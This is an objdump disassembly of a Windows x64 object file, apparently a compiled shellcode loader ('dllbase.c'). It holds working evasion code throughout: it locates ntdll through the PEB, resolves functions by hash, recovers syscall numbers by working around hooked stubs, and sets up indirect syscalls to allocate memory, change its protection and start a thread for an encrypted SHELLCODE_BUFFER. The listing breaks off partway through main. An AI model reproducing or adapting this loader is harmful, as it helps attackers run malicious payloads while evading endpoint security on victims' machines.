
25_dllbase_o_x64.bin:	file format coff-x86-64
architecture: x86_64
start address: 0x0000000000000000
Characteristics 0x4
	line numbers stripped

Time/Date               Thu Jan  1 08:00:00 1970

Sections:
Idx Name                            Size     VMA              Type
  0 .text                           00000040 0000000000000000 TEXT
  1 .data                           00000000 0000000000000000 DATA
  2 .bss                            00000000 0000000000000000 BSS
  3 .text$task_memcpy               00000030 0000000000000000 TEXT
  4 .xdata$task_memcpy              00000004 0000000000000000 DATA
  5 .pdata$task_memcpy              0000000c 0000000000000000 DATA
  6 .text$task_memset               00000020 0000000000000000 TEXT
  7 .xdata$task_memset              00000004 0000000000000000 DATA
  8 .pdata$task_memset              0000000c 0000000000000000 DATA
  9 .text$findNtdllViaLdr           00000040 0000000000000000 TEXT
 10 .xdata$findNtdllViaLdr          00000004 0000000000000000 DATA
 11 .pdata$findNtdllViaLdr          0000000c 0000000000000000 DATA
 12 .text$updateHash                00000020 0000000000000000 TEXT
 13 .xdata$updateHash               00000004 0000000000000000 DATA
 14 .pdata$updateHash               0000000c 0000000000000000 DATA
 15 .text$finalizeHash              00000020 0000000000000000 TEXT
 16 .xdata$finalizeHash             00000004 0000000000000000 DATA
 17 .pdata$finalizeHash             0000000c 0000000000000000 DATA
 18 .text$returnCharHash            00000030 0000000000000000 TEXT
 19 .xdata$returnCharHash           00000008 0000000000000000 DATA
 20 .pdata$returnCharHash           0000000c 0000000000000000 DATA
 21 .text$findFunctionPtr_basic     00000080 0000000000000000 TEXT
 22 .xdata$findFunctionPtr_basic    00000010 0000000000000000 DATA
 23 .pdata$findFunctionPtr_basic    0000000c 0000000000000000 DATA
 24 .text$pivotSyscallJumps         00000070 0000000000000000 TEXT
 25 .xdata$pivotSyscallJumps        00000004 0000000000000000 DATA
 26 .pdata$pivotSyscallJumps        0000000c 0000000000000000 DATA
 27 .text$getSyscallAddr            00000030 0000000000000000 TEXT
 28 .xdata$getSyscallAddr           00000004 0000000000000000 DATA
 29 .pdata$getSyscallAddr           0000000c 0000000000000000 DATA
 30 .text.startup.main              00000270 0000000000000000 TEXT
 31 .xdata.startup.main             00000018 0000000000000000 DATA
 32 .pdata.startup.main             0000000c 0000000000000000 DATA
 33 .text$DllMain                   00000010 0000000000000000 TEXT
 34 .xdata$DllMain                  00000004 0000000000000000 DATA
 35 .pdata$DllMain                  0000000c 0000000000000000 DATA
 36 .rdata$zzz                      00000020 0000000000000000 DATA
 37 .drectve                        00000010 0000000000000000 DATA
 38 .rdata$.refptr.KEY_BUFFER       00000010 0000000000000000 DATA
 39 .rdata$.refptr.SHELLCODE_BUFFER 00000010 0000000000000000 DATA
 40 .rdata$.refptr.SHELLCODE_SIZE   00000010 0000000000000000 DATA

SYMBOL TABLE:
[ 0](sec -2)(fl 0x00)(ty   0)(scl  67) (nx 1) 0x00000000 .file
AUX dllbase.c
[ 2](sec  1)(fl 0x00)(ty   0)(scl   6) (nx 0) 0x0000001e syscallArg7
[ 3](sec  1)(fl 0x00)(ty   0)(scl   6) (nx 0) 0x00000012 syscallArg6
[ 4](sec  1)(fl 0x00)(ty   0)(scl   6) (nx 0) 0x00000008 syscallArg4
[ 5](sec  1)(fl 0x00)(ty   0)(scl   6) (nx 0) 0x0000002a syscallArg12
[ 6](sec  4)(fl 0x00)(ty  20)(scl   2) (nx 1) 0x00000000 task_memcpy
AUX Unknown
[ 8](sec  7)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 task_memset
[ 9](sec 10)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 findNtdllViaLdr
[10](sec 13)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 updateHash
[11](sec 16)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 finalizeHash
[12](sec 19)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 returnCharHash
[13](sec 22)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 findFunctionPtr_basic
[14](sec 25)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 pivotSyscallJumps
[15](sec 28)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 getSyscallAddr
[16](sec 31)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 main
[17](sec 41)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .rdata$.refptr.SHELLCODE_SIZE
AUX scnlen 0x8 nreloc 1 nlnno 0 checksum 0x0 assoc 0 comdat 2
[19](sec 40)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .rdata$.refptr.SHELLCODE_BUFFER
AUX scnlen 0x8 nreloc 1 nlnno 0 checksum 0x0 assoc 0 comdat 2
[21](sec 39)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .rdata$.refptr.KEY_BUFFER
AUX scnlen 0x8 nreloc 1 nlnno 0 checksum 0x0 assoc 0 comdat 2
[23](sec 34)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 DllMain
[24](sec  1)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 WarCallNtAllocateVirtualMemory
[25](sec  1)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000002 WarCallNtProtectVirtualMemory
[26](sec  1)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000006 WarCallNtCreateThreadEx
[27](sec  1)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000004 WarCallNtWaitForSingleObject
[28](sec  1)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text
AUX scnlen 0x36 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[30](sec  2)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .data
AUX scnlen 0x0 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[32](sec  3)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .bss
AUX scnlen 0x0 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[34](sec  4)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$task_memcpy
AUX scnlen 0x24 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[36](sec  5)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$task_memcpy
AUX scnlen 0x4 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[38](sec  6)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$task_memcpy
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[40](sec  7)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$task_memset
AUX scnlen 0x18 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[42](sec  8)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$task_memset
AUX scnlen 0x4 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[44](sec  9)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$task_memset
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[46](sec 10)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$findNtdllViaLdr
AUX scnlen 0x34 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[48](sec 11)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$findNtdllViaLdr
AUX scnlen 0x4 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[50](sec 12)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$findNtdllViaLdr
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[52](sec 13)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$updateHash
AUX scnlen 0x18 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[54](sec 14)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$updateHash
AUX scnlen 0x4 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[56](sec 15)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$updateHash
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[58](sec 16)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$finalizeHash
AUX scnlen 0x17 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[60](sec 17)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$finalizeHash
AUX scnlen 0x4 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[62](sec 18)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$finalizeHash
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[64](sec 19)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$returnCharHash
AUX scnlen 0x29 nreloc 2 nlnno 0 checksum 0x0 assoc 0 comdat 0
[66](sec 20)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$returnCharHash
AUX scnlen 0x8 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[68](sec 21)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$returnCharHash
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[70](sec 22)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$findFunctionPtr_basic
AUX scnlen 0x72 nreloc 1 nlnno 0 checksum 0x0 assoc 0 comdat 0
[72](sec 23)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$findFunctionPtr_basic
AUX scnlen 0x10 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[74](sec 24)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$findFunctionPtr_basic
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[76](sec 25)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$pivotSyscallJumps
AUX scnlen 0x61 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[78](sec 26)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$pivotSyscallJumps
AUX scnlen 0x4 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[80](sec 27)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$pivotSyscallJumps
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[82](sec 28)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$getSyscallAddr
AUX scnlen 0x23 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[84](sec 29)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$getSyscallAddr
AUX scnlen 0x4 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[86](sec 30)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$getSyscallAddr
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[88](sec 31)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text.startup.main
AUX scnlen 0x26e nreloc 24 nlnno 0 checksum 0x0 assoc 0 comdat 0
[90](sec 32)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata.startup.main
AUX scnlen 0x18 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[92](sec 33)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata.startup.main
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[94](sec 34)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .text$DllMain
AUX scnlen 0x6 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[96](sec 35)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .xdata$DllMain
AUX scnlen 0x4 nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[98](sec 36)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .pdata$DllMain
AUX scnlen 0xc nreloc 3 nlnno 0 checksum 0x0 assoc 0 comdat 0
[100](sec 37)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .rdata$zzz
AUX scnlen 0x1e nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[102](sec 38)(fl 0x00)(ty   0)(scl   3) (nx 1) 0x00000000 .drectve
AUX scnlen 0xf nreloc 0 nlnno 0 checksum 0x0 assoc 0 comdat 0
[104](sec 41)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 .refptr.SHELLCODE_SIZE
[105](sec 40)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 .refptr.SHELLCODE_BUFFER
[106](sec 39)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 .refptr.KEY_BUFFER
[107](sec  0)(fl 0x00)(ty  20)(scl   2) (nx 0) 0x00000000 __main
[108](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 KEY_BUFFER
[109](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 SHELLCODE_BUFFER
[110](sec  0)(fl 0x00)(ty   0)(scl   2) (nx 0) 0x00000000 SHELLCODE_SIZE

Disassembly of section .text:

0000000000000000 <WarCallNtAllocateVirtualMemory>:
       0: eb 1c                        	jmp	0x1e <syscallArg7>

0000000000000002 <WarCallNtProtectVirtualMemory>:
       2: eb 0e                        	jmp	0x12 <syscallArg6>

0000000000000004 <WarCallNtWaitForSingleObject>:
       4: eb 02                        	jmp	0x8 <syscallArg4>

0000000000000006 <WarCallNtCreateThreadEx>:
       6: eb 22                        	jmp	0x2a <syscallArg12>

0000000000000008 <syscallArg4>:
       8: 49 89 ca                     	movq	%rcx, %r10
       b: 4c 89 c8                     	movq	%r9, %rax
       e: ff 64 24 28                  	jmpq	*0x28(%rsp)

0000000000000012 <syscallArg6>:
      12: 49 89 ca                     	movq	%rcx, %r10
      15: 48 8b 44 24 30               	movq	0x30(%rsp), %rax
      1a: ff 64 24 38                  	jmpq	*0x38(%rsp)

000000000000001e <syscallArg7>:
      1e: 49 89 ca                     	movq	%rcx, %r10
      21: 48 8b 44 24 38               	movq	0x38(%rsp), %rax
      26: ff 64 24 40                  	jmpq	*0x40(%rsp)

000000000000002a <syscallArg12>:
      2a: 49 89 ca                     	movq	%rcx, %r10
      2d: 48 8b 44 24 60               	movq	0x60(%rsp), %rax
      32: ff 64 24 68                  	jmpq	*0x68(%rsp)
      36: 90                           	nop
      37: 90                           	nop
      38: 90                           	nop
      39: 90                           	nop
      3a: 90                           	nop
      3b: 90                           	nop
      3c: 90                           	nop
      3d: 90                           	nop
      3e: 90                           	nop
      3f: 90                           	nop

Disassembly of section .text$task_memcpy:

0000000000000000 <task_memcpy>:
       0: 48 89 c8                     	movq	%rcx, %rax
       3: 48 85 c9                     	testq	%rcx, %rcx
       6: 74 19                        	je	0x21 <task_memcpy+0x21>
       8: 31 c9                        	xorl	%ecx, %ecx
       a: 48 85 d2                     	testq	%rdx, %rdx
       d: 74 12                        	je	0x21 <task_memcpy+0x21>
       f: 4c 39 c1                     	cmpq	%r8, %rcx
      12: 74 0f                        	je	0x23 <task_memcpy+0x23>
      14: 44 8a 0c 0a                  	movb	(%rdx,%rcx), %r9b
      18: 44 88 0c 08                  	movb	%r9b, (%rax,%rcx)
      1c: 48 ff c1                     	incq	%rcx
      1f: eb ee                        	jmp	0xf <task_memcpy+0xf>
      21: 31 c0                        	xorl	%eax, %eax
      23: c3                           	retq
      24: 90                           	nop
      25: 90                           	nop
      26: 90                           	nop
      27: 90                           	nop
      28: 90                           	nop
      29: 90                           	nop
      2a: 90                           	nop
      2b: 90                           	nop
      2c: 90                           	nop
      2d: 90                           	nop
      2e: 90                           	nop
      2f: 90                           	nop

Disassembly of section .text$task_memset:

0000000000000000 <task_memset>:
       0: 48 89 c8                     	movq	%rcx, %rax
       3: 31 c9                        	xorl	%ecx, %ecx
       5: 48 85 c0                     	testq	%rax, %rax
       8: 74 0d                        	je	0x17 <task_memset+0x17>
       a: 49 39 c8                     	cmpq	%rcx, %r8
       d: 74 08                        	je	0x17 <task_memset+0x17>
       f: 88 14 08                     	movb	%dl, (%rax,%rcx)
      12: 48 ff c1                     	incq	%rcx
      15: eb f3                        	jmp	0xa <task_memset+0xa>
      17: c3                           	retq
      18: 90                           	nop
      19: 90                           	nop
      1a: 90                           	nop
      1b: 90                           	nop
      1c: 90                           	nop
      1d: 90                           	nop
      1e: 90                           	nop
      1f: 90                           	nop

Disassembly of section .text$findNtdllViaLdr:

0000000000000000 <findNtdllViaLdr>:
       0: 65 48 8b 04 25 60 00 00 00   	movq	%gs:0x60, %rax
       9: 48 8b 40 18                  	movq	0x18(%rax), %rax
       d: 66 81 38 4d 5a               	cmpw	$0x5a4d, (%rax)         # imm = 0x5A4D
      12: 75 1a                        	jne	0x2e <findNtdllViaLdr+0x2e>
      14: 48 63 50 3c                  	movslq	0x3c(%rax), %rdx
      18: 48 8d 4a c0                  	leaq	-0x40(%rdx), %rcx
      1c: 48 81 f9 bf 03 00 00         	cmpq	$0x3bf, %rcx            # imm = 0x3BF
      23: 77 09                        	ja	0x2e <findNtdllViaLdr+0x2e>
      25: 81 3c 10 50 45 00 00         	cmpl	$0x4550, (%rax,%rdx)    # imm = 0x4550
      2c: 74 05                        	je	0x33 <findNtdllViaLdr+0x33>
      2e: 48 ff c8                     	decq	%rax
      31: eb da                        	jmp	0xd <findNtdllViaLdr+0xd>
      33: c3                           	retq
      34: 90                           	nop
      35: 90                           	nop
      36: 90                           	nop
      37: 90                           	nop
      38: 90                           	nop
      39: 90                           	nop
      3a: 90                           	nop
      3b: 90                           	nop
      3c: 90                           	nop
      3d: 90                           	nop
      3e: 90                           	nop
      3f: 90                           	nop

Disassembly of section .text$updateHash:

0000000000000000 <updateHash>:
       0: 41 89 c8                     	movl	%ecx, %r8d
       3: 0f be ca                     	movsbl	%dl, %ecx
       6: 44 01 c1                     	addl	%r8d, %ecx
       9: 89 c8                        	movl	%ecx, %eax
       b: c1 e8 08                     	shrl	$0x8, %eax
       e: 01 c8                        	addl	%ecx, %eax
      10: 89 c1                        	movl	%eax, %ecx
      12: c1 e1 07                     	shll	$0x7, %ecx
      15: 31 c8                        	xorl	%ecx, %eax
      17: c3                           	retq
      18: 90                           	nop
      19: 90                           	nop
      1a: 90                           	nop
      1b: 90                           	nop
      1c: 90                           	nop
      1d: 90                           	nop
      1e: 90                           	nop
      1f: 90                           	nop

Disassembly of section .text$finalizeHash:

0000000000000000 <finalizeHash>:
       0: 89 c8                        	movl	%ecx, %eax
       2: 83 f0 09                     	xorl	$0x9, %eax
       5: 8d 14 08                     	leal	(%rax,%rcx), %edx
       8: 89 d0                        	movl	%edx, %eax
       a: c1 e0 0d                     	shll	$0xd, %eax
       d: 31 d0                        	xorl	%edx, %eax
       f: 89 c2                        	movl	%eax, %edx
      11: c1 ea 13                     	shrl	$0x13, %edx
      14: 01 d0                        	addl	%edx, %eax
      16: c3                           	retq
      17: 90                           	nop
      18: 90                           	nop
      19: 90                           	nop
      1a: 90                           	nop
      1b: 90                           	nop
      1c: 90                           	nop
      1d: 90                           	nop
      1e: 90                           	nop
      1f: 90                           	nop

Disassembly of section .text$returnCharHash:

0000000000000000 <returnCharHash>:
       0: 48 83 ec 28                  	subq	$0x28, %rsp
       4: 49 89 c9                     	movq	%rcx, %r9
       7: b9 10 00 00 00               	movl	$0x10, %ecx
       c: 41 0f be 11                  	movsbl	(%r9), %edx
      10: 84 d2                        	testb	%dl, %dl
      12: 74 0c                        	je	0x20 <returnCharHash+0x20>
      14: 49 ff c1                     	incq	%r9
      17: e8 00 00 00 00               	callq	0x1c <returnCharHash+0x1c>
		0000000000000018:  IMAGE_REL_AMD64_REL32	.text$updateHash
      1c: 89 c1                        	movl	%eax, %ecx
      1e: eb ec                        	jmp	0xc <returnCharHash+0xc>
      20: 48 83 c4 28                  	addq	$0x28, %rsp
      24: e9 00 00 00 00               	jmp	0x29 <returnCharHash+0x29>
		0000000000000025:  IMAGE_REL_AMD64_REL32	.text$finalizeHash
      29: 90                           	nop
      2a: 90                           	nop
      2b: 90                           	nop
      2c: 90                           	nop
      2d: 90                           	nop
      2e: 90                           	nop
      2f: 90                           	nop

Disassembly of section .text$findFunctionPtr_basic:

0000000000000000 <findFunctionPtr_basic>:
       0: 55                           	pushq	%rbp
       1: 57                           	pushq	%rdi
       2: 56                           	pushq	%rsi
       3: 53                           	pushq	%rbx
       4: 48 83 ec 28                  	subq	$0x28, %rsp
       8: 45 31 db                     	xorl	%r11d, %r11d
       b: 48 63 42 3c                  	movslq	0x3c(%rdx), %rax
       f: 8b 9c 10 88 00 00 00         	movl	0x88(%rax,%rdx), %ebx
      16: 48 01 d3                     	addq	%rdx, %rbx
      19: 48 89 cf                     	movq	%rcx, %rdi
      1c: 49 89 d2                     	movq	%rdx, %r10
      1f: 8b 73 20                     	movl	0x20(%rbx), %esi
      22: 8b 6b 18                     	movl	0x18(%rbx), %ebp
      25: 48 01 d6                     	addq	%rdx, %rsi
      28: 44 39 dd                     	cmpl	%r11d, %ebp
      2b: 76 3a                        	jbe	0x67 <findFunctionPtr_basic+0x67>
      2d: 42 8b 0c 9e                  	movl	(%rsi,%r11,4), %ecx
      31: 4c 01 d1                     	addq	%r10, %rcx
      34: e8 00 00 00 00               	callq	0x39 <findFunctionPtr_basic+0x39>
		0000000000000035:  IMAGE_REL_AMD64_REL32	.text$returnCharHash
      39: 41 89 c0                     	movl	%eax, %r8d
      3c: 49 8d 43 01                  	leaq	0x1(%r11), %rax
      40: 41 39 f8                     	cmpl	%edi, %r8d
      43: 75 1d                        	jne	0x62 <findFunctionPtr_basic+0x62>
      45: 8b 53 24                     	movl	0x24(%rbx), %edx
      48: 4d 01 db                     	addq	%r11, %r11
      4b: 8b 43 1c                     	movl	0x1c(%rbx), %eax
      4e: 4d 01 d3                     	addq	%r10, %r11
      51: 41 0f b7 14 13               	movzwl	(%r11,%rdx), %edx
      56: 49 8d 14 92                  	leaq	(%r10,%rdx,4), %rdx
      5a: 8b 04 02                     	movl	(%rdx,%rax), %eax
      5d: 4c 01 d0                     	addq	%r10, %rax
      60: eb 07                        	jmp	0x69 <findFunctionPtr_basic+0x69>
      62: 49 89 c3                     	movq	%rax, %r11
      65: eb c1                        	jmp	0x28 <findFunctionPtr_basic+0x28>
      67: 31 c0                        	xorl	%eax, %eax
      69: 48 83 c4 28                  	addq	$0x28, %rsp
      6d: 5b                           	popq	%rbx
      6e: 5e                           	popq	%rsi
      6f: 5f                           	popq	%rdi
      70: 5d                           	popq	%rbp
      71: c3                           	retq
      72: 90                           	nop
      73: 90                           	nop
      74: 90                           	nop
      75: 90                           	nop
      76: 90                           	nop
      77: 90                           	nop
      78: 90                           	nop
      79: 90                           	nop
      7a: 90                           	nop
      7b: 90                           	nop
      7c: 90                           	nop
      7d: 90                           	nop
      7e: 90                           	nop
      7f: 90                           	nop

Disassembly of section .text$pivotSyscallJumps:

0000000000000000 <pivotSyscallJumps>:
       0: 80 79 ff cc                  	cmpb	$-0x34, -0x1(%rcx)
       4: 74 58                        	je	0x5e <pivotSyscallJumps+0x5e>
       6: 45 85 c0                     	testl	%r8d, %r8d
       9: 75 04                        	jne	0xf <pivotSyscallJumps+0xf>
       b: 48 83 e9 20                  	subq	$0x20, %rcx
       f: 44 8a 41 03                  	movb	0x3(%rcx), %r8b
      13: 44 8a 09                     	movb	(%rcx), %r9b
      16: 41 80 f8 e9                  	cmpb	$-0x17, %r8b
      1a: 74 06                        	je	0x22 <pivotSyscallJumps+0x22>
      1c: 41 80 f9 e9                  	cmpb	$-0x17, %r9b
      20: 75 07                        	jne	0x29 <pivotSyscallJumps+0x29>
      22: ff c2                        	incl	%edx
      24: 45 31 c0                     	xorl	%r8d, %r8d
      27: eb d7                        	jmp	0x0 <pivotSyscallJumps>
      29: 31 c0                        	xorl	%eax, %eax
      2b: 41 80 f9 4c                  	cmpb	$0x4c, %r9b
      2f: 75 2f                        	jne	0x60 <pivotSyscallJumps+0x60>
      31: 80 79 01 8b                  	cmpb	$-0x75, 0x1(%rcx)
      35: 75 29                        	jne	0x60 <pivotSyscallJumps+0x60>
      37: 80 79 02 d1                  	cmpb	$-0x2f, 0x2(%rcx)
      3b: 75 21                        	jne	0x5e <pivotSyscallJumps+0x5e>
      3d: 41 80 f8 b8                  	cmpb	$-0x48, %r8b
      41: 75 1b                        	jne	0x5e <pivotSyscallJumps+0x5e>
      43: 80 79 06 00                  	cmpb	$0x0, 0x6(%rcx)
      47: 75 17                        	jne	0x60 <pivotSyscallJumps+0x60>
      49: 0f b6 41 05                  	movzbl	0x5(%rcx), %eax
      4d: c1 e0 08                     	shll	$0x8, %eax
      50: 41 89 c0                     	movl	%eax, %r8d
      53: 0f b6 41 04                  	movzbl	0x4(%rcx), %eax
      57: 44 09 c0                     	orl	%r8d, %eax
      5a: 01 d0                        	addl	%edx, %eax
      5c: eb 02                        	jmp	0x60 <pivotSyscallJumps+0x60>
      5e: 31 c0                        	xorl	%eax, %eax
      60: c3                           	retq
      61: 90                           	nop
      62: 90                           	nop
      63: 90                           	nop
      64: 90                           	nop
      65: 90                           	nop
      66: 90                           	nop
      67: 90                           	nop
      68: 90                           	nop
      69: 90                           	nop
      6a: 90                           	nop
      6b: 90                           	nop
      6c: 90                           	nop
      6d: 90                           	nop
      6e: 90                           	nop
      6f: 90                           	nop

Disassembly of section .text$getSyscallAddr:

0000000000000000 <getSyscallAddr>:
       0: 48 89 c8                     	movq	%rcx, %rax
       3: 48 8d 51 14                  	leaq	0x14(%rcx), %rdx
       7: 80 38 0f                     	cmpb	$0xf, (%rax)
       a: 75 0c                        	jne	0x18 <getSyscallAddr+0x18>
       c: 80 78 01 05                  	cmpb	$0x5, 0x1(%rax)
      10: 75 06                        	jne	0x18 <getSyscallAddr+0x18>
      12: 80 78 02 c3                  	cmpb	$-0x3d, 0x2(%rax)
      16: 74 0a                        	je	0x22 <getSyscallAddr+0x22>
      18: 48 ff c0                     	incq	%rax
      1b: 48 39 c2                     	cmpq	%rax, %rdx
      1e: 75 e7                        	jne	0x7 <getSyscallAddr+0x7>
      20: 31 c0                        	xorl	%eax, %eax
      22: c3                           	retq
      23: 90                           	nop
      24: 90                           	nop
      25: 90                           	nop
      26: 90                           	nop
      27: 90                           	nop
      28: 90                           	nop
      29: 90                           	nop
      2a: 90                           	nop
      2b: 90                           	nop
      2c: 90                           	nop
      2d: 90                           	nop
      2e: 90                           	nop
      2f: 90                           	nop

Disassembly of section .text.startup.main:

0000000000000000 <main>:
       0: 41 57                        	pushq	%r15
       2: 41 56                        	pushq	%r14
       4: 41 55                        	pushq	%r13
       6: 41 54                        	pushq	%r12
       8: 55                           	pushq	%rbp
       9: 57                           	pushq	%rdi
       a: 56                           	pushq	%rsi
       b: 53                           	pushq	%rbx
       c: 48 81 ec a8 00 00 00         	subq	$0xa8, %rsp
      13: e8 00 00 00 00               	callq	0x18 <main+0x18>
		0000000000000014:  IMAGE_REL_AMD64_REL32	__main
      18: e8 00 00 00 00               	callq	0x1d <main+0x1d>
		0000000000000019:  IMAGE_REL_AMD64_REL32	.text$findNtdllViaLdr
      1d: 49 89 c4                     	movq	%rax, %r12
      20: 48 85 c0                     	testq	%rax, %rax
      23: 0f 84 31 02 00 00            	je	0x25a <main+0x25a>
      29: 48 8b 35 00 00 00 00         	movq	(%rip), %rsi            # 0x30 <main+0x30>
		000000000000002c:  IMAGE_REL_AMD64_REL32	.refptr.SHELLCODE_SIZE
      30: 4c 89 e2                     	movq	%r12, %rdx
      33: b9 10 39 1f ce               	movl	$0xce1f3910, %ecx       # imm = 0xCE1F3910
      38: 48 c7 84 24 88 00 00 00 00 00 00 00  	movq	$0x0, 0x88(%rsp)
      44: 48 c7 84 24 98 00 00 00 00 00 00 00  	movq	$0x0, 0x98(%rsp)
      50: 48 63 06                     	movslq	(%rsi), %rax
      53: 48 89 84 24 90 00 00 00      	movq	%rax, 0x90(%rsp)
      5b: e8 00 00 00 00               	callq	0x60 <main+0x60>
		000000000000005c:  IMAGE_REL_AMD64_REL32	.text$findFunctionPtr_basic
      60: 4c 89 e2                     	movq	%r12, %rdx
      63: b9 11 15 41 df               	movl	$0xdf411511, %ecx       # imm = 0xDF411511
      68: 49 89 c5                     	movq	%rax, %r13
      6b: e8 00 00 00 00               	callq	0x70 <main+0x70>
		000000000000006c:  IMAGE_REL_AMD64_REL32	.text$findFunctionPtr_basic
      70: 4c 89 e2                     	movq	%r12, %rdx
      73: b9 15 03 47 6a               	movl	$0x6a470315, %ecx       # imm = 0x6A470315
      78: 49 89 c7                     	movq	%rax, %r15
      7b: e8 00 00 00 00               	callq	0x80 <main+0x80>
		000000000000007c:  IMAGE_REL_AMD64_REL32	.text$findFunctionPtr_basic
      80: 4c 89 e2                     	movq	%r12, %rdx
      83: b9 58 3f 1c d9               	movl	$0xd91c3f58, %ecx       # imm = 0xD91C3F58
      88: 49 89 c6                     	movq	%rax, %r14
      8b: e8 00 00 00 00               	callq	0x90 <main+0x90>
		000000000000008c:  IMAGE_REL_AMD64_REL32	.text$findFunctionPtr_basic
      90: 4c 89 e9                     	movq	%r13, %rcx
      93: 41 b8 01 00 00 00            	movl	$0x1, %r8d
      99: 31 d2                        	xorl	%edx, %edx
      9b: 49 89 c3                     	movq	%rax, %r11
